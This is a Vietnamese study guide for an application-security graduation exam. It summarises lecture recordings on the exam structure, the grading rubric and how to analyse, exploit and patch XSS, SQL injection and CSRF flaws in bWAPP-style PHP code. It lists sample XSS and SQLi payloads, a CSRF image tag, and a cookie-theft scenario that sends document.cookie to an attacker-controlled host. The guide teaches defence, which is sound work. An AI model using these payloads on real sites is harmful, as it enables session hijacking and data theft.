# TỔNG HỢP LỜI DẶN DÒ, CẤU TRÚC ĐỀ THI & HƯỚNG DẪN ÔN TẬP MÔN TỐT NGHIỆP 2 (TN2)

> **Nguồn trích xuất**: Toàn bộ dữ liệu ghi hình cuộc họp MS Teams (Buổi 1, Buổi 3, Buổi 5 và Buổi chữa bài tập khai thác lỗ hổng ngày 27/11/2026).  
> **Giảng viên giảng dạy**: Cô giáo bộ môn An toàn ứng dụng - Khoa An toàn thông tin, Học viện Kỹ thuật Mật mã.  
> **Mục tiêu**: Cung cấp bức tranh toàn diện, chính xác 100% về cấu trúc đề thi, barem chấm điểm và các lưu ý sống còn để sinh viên đạt điểm tuyệt đối.

---

## 1. Cấu trúc Đề thi Môn Tốt nghiệp 2 (TN2)

Trong video Buổi 1, Buổi 3 và Buổi 5, cô giáo đã công bố cấu trúc đề thi chính thức:

```mermaid
pie title "CẤU TRÚC ĐỀ THI TỐT NGHIỆP 2 (TỔNG 4 CÂU / 10 ĐIỂM)"
    "Câu 1: Lý thuyết Tổng quan / Thiết kế an toàn" : 2.0
    "Câu 2: Lý thuyết Kiểm thử / OWASP / CVSS" : 2.0
    "Câu 3: Bài tập Phân tích & Khai thác lỗ hổng Web" : 3.0
    "Câu 4: Bài tập Vá lỗi & Xây dựng ứng dụng an toàn" : 3.0
```

- **Tổng số câu hỏi**: **4 câu hỏi tự luận** làm bài trên giấy thi (Thời gian: 90 phút).
- **Phân bổ nội dung**:
  1. **02 Câu Lý thuyết (Khoảng 4.0 - 4.5 điểm)**:
     - Lấy trực tiếp từ ngân hàng các câu hỏi ôn tập Buổi 1, Buổi 2 và Buổi 3:
       - *Nguyên tắc Đặc quyền tối thiểu (Least Privilege)* và các rủi ro khi vi phạm.
       - *Mô hình CIA Triad* và vai trò của từng yếu tố trong bảo vệ dữ liệu.
       - *Phân biệt DoS vs Privilege Escalation*, hướng tấn công nào nguy hiểm hơn và tại sao.
       - *Lý do loại bỏ lỗ hổng ở giai đoạn Thiết kế (Design Phase)* hiệu quả và tiết kiệm chi phí hơn giai đoạn Vận hành (Deployment Phase) - Mô hình Boehm.
       - *Mô hình hóa hiểm họa STRIDE* và bài toán áp dụng thực tế (ví dụ: ứng dụng đặt vé máy bay trực tuyến, ngân hàng số).
       - *10 lỗ hổng an toàn ứng dụng web phổ biến theo OWASP Top 10 (2025/2021)*: bản chất, 5 biện pháp phòng ngừa chung, ví dụ và kịch bản khai thác.
       - *Quy trình khai thác lỗ hổng chuẩn mực (5 bước)*.
       - *Phân loại lỗ hổng Định tính vs Định lượng*; thang điểm và các mức đánh giá (Severity Ratings) của **CVSS**.
       - *So sánh Phân tích tĩnh (SAST) vs Phân tích động (DAST)*; giải thích tại sao SAST có tỷ lệ cảnh báo sai (False Positive) cao và các công nghệ kết hợp (IAST, Hybrid, SCA) để khắc phục.
       - *Kỹ thuật Fuzzing Testing*, tại sao là trường hợp riêng của Fault Injection, và ưu điểm vượt trội khi kiểm thử hộp đen không có mã nguồn.
     - **Lời dặn của cô giáo**: *"Tất cả những câu hỏi lý thuyết này các bạn bắt buộc phải tự tay viết ra giấy làm thành một tập đề cương hoàn chỉnh của mình. Tôi sẽ không chữa lại lý thuyết trên lớp vì trong slide bài giảng đã có đầy đủ. Ai làm cẩn thận thì khi đi thi chỉ việc tái hiện lại là được điểm tối đa."*
  2. **02 Câu Bài tập Thực hành (Khoảng 5.5 - 6.0 điểm, mỗi câu từ 2.7 - 3.0 điểm)**:
     - Cho một đoạn mã nguồn ứng dụng web thực tế (các kịch bản dựa trên ứng dụng lỗ hổng kinh điển bWAPP):
       - *Dạng 1 (Khai thác lỗ hổng)*: Nhận diện lỗ hổng, phân tích nguyên nhân và xây dựng kịch bản khai thác chi tiết.
       - *Dạng 2 (Xây dựng ứng dụng an toàn / Vá lỗi)*: Viết lại đoạn mã nguồn an toàn tuyệt đối.
     - Các bài tập trọng tâm đã chữa:
       - **Bài 01**: Reflected XSS trong `hello.php` (lỗi không lọc dữ liệu `firstname`, `lastname`).
       - **Bài 02**: Reflected & DOM-based XSS trong ngữ cảnh JSON và thuộc tính `innerHTML` (tìm kiếm phim Marvel).
       - **Bài 03**: Reflected XSS trong thẻ liên kết `<a>` và SQL Injection trong chức năng Vote phim.
       - **Bài 04**: Các lỗ hổng trong chức năng Đổi mật khẩu (Truyền mật khẩu qua GET, thiếu Anti-CSRF token, thiếu xác thực mật khẩu hiện tại, băm SHA-1 không salt).
       - **Bài 05**: SQL Injection trong chức năng tìm kiếm phim với mệnh đề `LIKE '%...%'` và in lỗi qua `mysql_error()`.

---

## 2. Bareme Điểm Chuẩn và 4 Bước Bắt Buộc Khi Làm Bài Tập Thực Hành

Trong video Buổi 5 và Buổi chữa bài tập ngày 27/11/2026, cô giáo đã hướng dẫn chi tiết từng bareme điểm nhỏ của một câu bài tập (2.7 - 3.0 điểm). Sinh viên **phải trình bày đủ 4 phần rõ ràng**, không được gộp:

```mermaid
flowchart LR
    P1["1. Mô tả hoạt động<br>(0.25 - 0.5 đ)"] --> P2["2. Phân tích lỗ hổng<br>(0.5 - 0.75 đ)"]
    P2 --> P3["3. Kịch bản khai thác<br>(0.75 - 1.0 đ)"]
    P3 --> P4["4. Chỉnh sửa mã nguồn<br>(0.75 - 1.0 đ)"]
```

### Bước 1: Mô tả hoạt động của trang web (0.25 - 0.5 điểm)
- **Lời cô giáo dặn**: *"0.25 điểm đầu tiên là cho phần mô tả ở phía giao diện người dùng, sau đó mới đến phần mô tả xử lý ở phía server. Các bạn phải trình bày theo đúng quy trình từ Client đến Server."*
- **Cách viết chuẩn để ăn trọn điểm**:
  1. *Phía Client (Giao diện)*:
     - Nêu tiêu đề trang web, các đoạn văn bản hướng dẫn.
     - Liệt kê chi tiết các thẻ form: Form gửi đi đâu (`action`), phương thức gì (`GET` hay `POST`).
     - Tên các ô nhập liệu (`input name="..."`), kiểu dữ liệu (`type="text"`, `type="password"`).
     - Nút bấm gửi (`button type="submit"`), nhãn nút là gì.
     - Các bảng dữ liệu hiển thị (nếu có: gồm những cột nào).
  2. *Phía Server (Xử lý backend)*:
     - Server nhận các tham số nào từ mảng `$_GET`, `$_POST`, hay `$_REQUEST`.
     - Kiểm tra điều kiện gì (hàm `isset()`, kiểm tra rỗng, kiểm tra khớp mật khẩu).
     - Xử lý dữ liệu ra sao (nối chuỗi SQL, gọi hàm CSDL, gán chuỗi JSON).
     - Phản hồi trả về cho người dùng (in thông báo chào mừng, in bảng kết quả, hoặc báo lỗi).

---

### Bước 2: Phân tích và tìm lỗ hổng an toàn (0.5 - 0.75 điểm)
- **Lời cô giáo dặn**: *"Phải chỉ rõ chính xác lỗ hổng tên là gì, nằm ở dòng code số mấy trong đề bài, và giải thích bản chất vì sao dòng code đó lại gây ra lỗ hổng."*
- **Cách viết chuẩn**:
  1. Gọi tên chính xác của lỗ hổng (ví dụ: *Lỗ hổng Cross-Site Scripting dạng phản xạ - Reflected XSS*, hoặc *Lỗ hổng SQL Injection dạng Union-based trong mệnh đề LIKE*).
  2. **Trích dẫn chính xác dòng code bị lỗi** từ đề bài (Ví dụ: `Dòng 20: echo "Xin chào " . $firstname;` hoặc `Dòng 15: $sql = "SELECT * FROM movies WHERE title LIKE '%" . $title . "%'";`).
  3. **Giải thích nguyên nhân kỹ thuật**: Dữ liệu từ người dùng gửi lên không được kiểm tra tính hợp lệ (Input Validation), không được mã hóa đầu ra (Output Encoding), hoặc nối chuỗi trực tiếp vào câu lệnh thông dịch mà không dùng Prepared Statements.

---

### Bước 3: Thực hiện kịch bản khai thác lỗ hổng (0.75 - 1.0 điểm)
- **Lời cô giáo dặn**: *"Kịch bản khai thác không được chỉ viết mỗi một câu alert(1) chung chung. Muốn điểm tối đa, các bạn phải viết kịch bản hoàn chỉnh từ bước thăm dò, payload PoC, đến kịch bản tấn công thực tế gây thiệt hại (ví dụ đánh cắp Cookie phiên làm việc hoặc trích xuất dữ liệu tài khoản admin)."*
- **Cách viết chuẩn**:
  1. *Bước 1 (Thăm dò / Probing)*: Nhập ký tự đặc biệt (`'`, `<`, `>`) để xem phản ứng và lỗi của máy chủ.
  2. *Bước 2 (Payload minh họa PoC)*:
     - Với XSS: Nhập `<script>alert('XSS');</script>` hoặc `"><img src=x onerror=alert(1)>`.
     - Với SQLi: Nhập `' OR 1=1 -- ` hoặc `' UNION SELECT 1, 2, 3 -- `.
     - Chỉ rõ URL và yêu cầu HTTP được gửi đi.
  3. *Bước 3 (Kịch bản tấn công thực tế)*:
     - Với XSS: Mô tả kịch bản đánh cắp Cookie: Kẻ tấn công dựng file `get.php` (hoặc `cookie.php`) trên server của mình (`http://attacker.com/get.php?cookie=...`), lừa nạn nhân bấm vào link chứa payload `new Image().src = ... + document.cookie`, từ đó chiếm đoạt Session ID của nạn nhân.
     - Với SQLi: Trích xuất các trường `login` và `password` từ bảng `users`.
     - Với Đổi mật khẩu / CSRF: Mô tả kịch bản gửi thẻ `<img src="http://target.com/change_password.php?password_new=123&action=change">` để tự động đổi mật khẩu nạn nhân mà nạn nhân không hay biết.

---

### Bước 4: Chỉnh sửa mã nguồn để đảm bảo an toàn (0.75 - 1.0 điểm)
- **Lời cô giáo dặn**: *"Phần sửa mã nguồn các bạn phải viết lại code cụ thể, không được ghi lý thuyết chung chung là 'cần lọc dữ liệu'. Phải viết rõ hàm nào, câu lệnh nào, và sửa đúng vị trí."*
- **Các quy tắc sửa code bắt buộc**:
  1. *Chống XSS*:
     - Sử dụng hàm `htmlspecialchars($bien, ENT_QUOTES, 'UTF-8')`.
     - Nếu trong ngữ cảnh JavaScript/JSON: Dùng `json_encode($data, JSON_HEX_TAG | JSON_HEX_APOS | JSON_HEX_QUOT | JSON_HEX_AMP)` và ở client dùng `textContent` thay vì `innerHTML`.
  2. *Chống SQL Injection*:
     - Thay thế toàn bộ nối chuỗi bằng **Prepared Statements (Tham số hóa truy vấn)**:
       ```php
       $stmt = $link->prepare("SELECT ... WHERE title LIKE ?");
       $param = "%" . $title . "%";
       $stmt->bind_param("s", $param);
       $stmt->execute();
       ```
     - Nâng cấp từ thư viện lỗi thời `mysql_*` lên `mysqli` hoặc `PDO`.
     - Tắt hiển thị lỗi chi tiết `die(mysql_error())`.
  3. *Chống CSRF & Bảo mật Đổi mật khẩu*:
     - Chuyển `GET` sang `POST` (đọc từ `$_POST`).
     - Bắt buộc kiểm tra Mật khẩu hiện tại (Current password).
     - Thêm Anti-CSRF Token bằng `bin2hex(random_bytes(32))` và kiểm tra bằng `hash_equals()`.
     - Băm mật khẩu bằng `password_hash($pass, PASSWORD_BCRYPT)`.

---

## 3. Các Lưu Ý Sống Còn Khi Đi Thi (Giảng viên nhấn mạnh)

1. **Vấn đề số dòng code trong đề thi thật**:
   - Trong video, cô giáo đặc biệt nhắc nhở: *Trong đề thi thật, đoạn mã nguồn có thể được định dạng lại, số thứ tự dòng có thể bị xê dịch so với bài tập trên lớp (ví dụ đề thi ghi dòng 17-18 thay vì dòng 20-21). Sinh viên phải đọc kỹ mã nguồn của đề thi trước mặt để xác định chính xác dòng code bị lỗi, tránh học vẹt số dòng từ tài liệu ôn tập!*
2. **Kỹ năng viết code ra giấy**:
   - Đề thi là tự luận viết tay ra giấy thi. Việc viết code bằng bút mực rất dễ bị gạch xóa nếu không suy nghĩ kỹ trước.
   - Hãy nháp trước cấu trúc câu lệnh (đặc biệt là cú pháp `prepare`, `bind_param`, `htmlspecialchars`, dấu chấm phẩy `;`) trước khi chép sạch vào bài thi.
3. **Giải thích nguyên lý khi viết kịch bản**:
   - Khi đưa ra một payload (ví dụ: `laptop%' OR 1=1 -- `), phải giải thích rõ:
     - Dấu nháy đơn `'` dùng để làm gì? (Đóng chuỗi tìm kiếm trước đó).
     - Ký tự `%` dùng để làm gì? (Khớp với ký tự đại diện của SQL).
     - Mệnh đề `OR 1=1` có tác dụng gì? (Tạo điều kiện luôn đúng để lấy toàn bộ dữ liệu).
     - Dấu `-- ` có tác dụng gì? (Chú thích/vô hiệu hóa toàn bộ phần câu lệnh SQL gốc phía sau).
   - Việc giải thích chi tiết như vậy giúp người chấm thấy rõ sinh viên thực sự hiểu bản chất kỹ thuật chứ không phải học thuộc lòng máy móc.

---

## 4. Buổi chữa xây dựng ứng dụng an toàn ngày 04/12/2026

Nguồn: [transcript tự động](Transcripts/buoi_chua_bai_xay_dung_ung_dung_an_toan.md), cần đối chiếu video vì nhận dạng có thể sai; hình đề và thang điểm nằm trong `Keyframes/buoi_chua_bai_xay_dung_ung_dung_an_toan/`. Mốc thời gian tính từ đầu video.

- **Phạm vi [00:01, 35:40, 49:00]:** phần xây dựng chức năng trị giá 3 điểm; cô chữa chi tiết chức năng thêm sản phẩm, sau đó hướng dẫn ngắn hơn với sửa sản phẩm và tìm kiếm sản phẩm. Ba đề dùng các thông số CSDL, vai trò và biến phiên riêng, cần đọc theo từng đề.
- **Thang điểm bài thêm [10:55–12:40]:** khởi tạo phiên 0,25; kiểm tra vai trò 0,25; kết nối CSDL đúng cú pháp 0,25 và đúng tham số 0,25; truy vấn danh mục 0,25; hiển thị danh mục 0,25; lấy dữ liệu form 0,25; INSERT 0,5; điều hướng 0,25; biện pháp chống SQL injection, XSS, CSRF 0,5. Cô nói làm được thành phần nào được chấm thành phần đó; không cần chờ hoàn chỉnh cả bài mới có điểm.
- **Cách trình bày [14:19–14:56, 16:36–17:57]:** đọc kỹ cái đề đã cho và chỉ ra vị trí thêm/sửa; chép lại phần giao diện sẵn có không được điểm cho phần đã cho. Kiểm tra chính xác tên vai trò, biến phiên, cơ sở dữ liệu và các trường. Ví dụ sửa phải nạp đúng sản phẩm, giữ mã sản phẩm khi gửi cập nhật và mã hóa dữ liệu hiển thị [40:25, 46:20].
- **Chỗ dễ nhầm ở bài tìm kiếm [52:13–53:11]:** bảng kết quả yêu cầu cột loại sản phẩm, nhưng lược đồ trên slide không có trường loại. Cô dặn vẫn giữ cột đó, có thể để trống hoặc ghi giá trị giả định; không tự bỏ cột vì không truy vấn được. Trong ứng dụng thực tế cần xác nhận lược đồ trước khi gán loại.
- **Nhiệm vụ sau buổi học [62:37–63:18]:** cô nói đã chữa ba bài, trong đó một bài chưa được giao và hai bài đã giao. Sinh viên có bài chưa đúng sửa lại và gửi thêm vào đúng nhóm lớp tương ứng với bài, ghi rõ là bài sửa; không xóa bài cũ. Người đã làm đúng thì không cần sửa lại.
- **Tuần sau [64:02–64:24]:** sẽ có bài tập và một buổi chữa; cô dự kiến chủ yếu đưa định hướng và không đi sâu từng câu lệnh như bài đầu. Đoạn ghi âm này không xác định ngày giờ học hoặc hạn nộp cụ thể, nên không tự suy ra lịch.

Lời giải minh họa và mã thực hành: [bài giải xây dựng ứng dụng an toàn](../Bai_Tap_va_Loi_Giai/BAI_TAP_XAY_DUNG_UNG_DUNG_AN_TOAN_CHUAN_CO_CHUA.md).
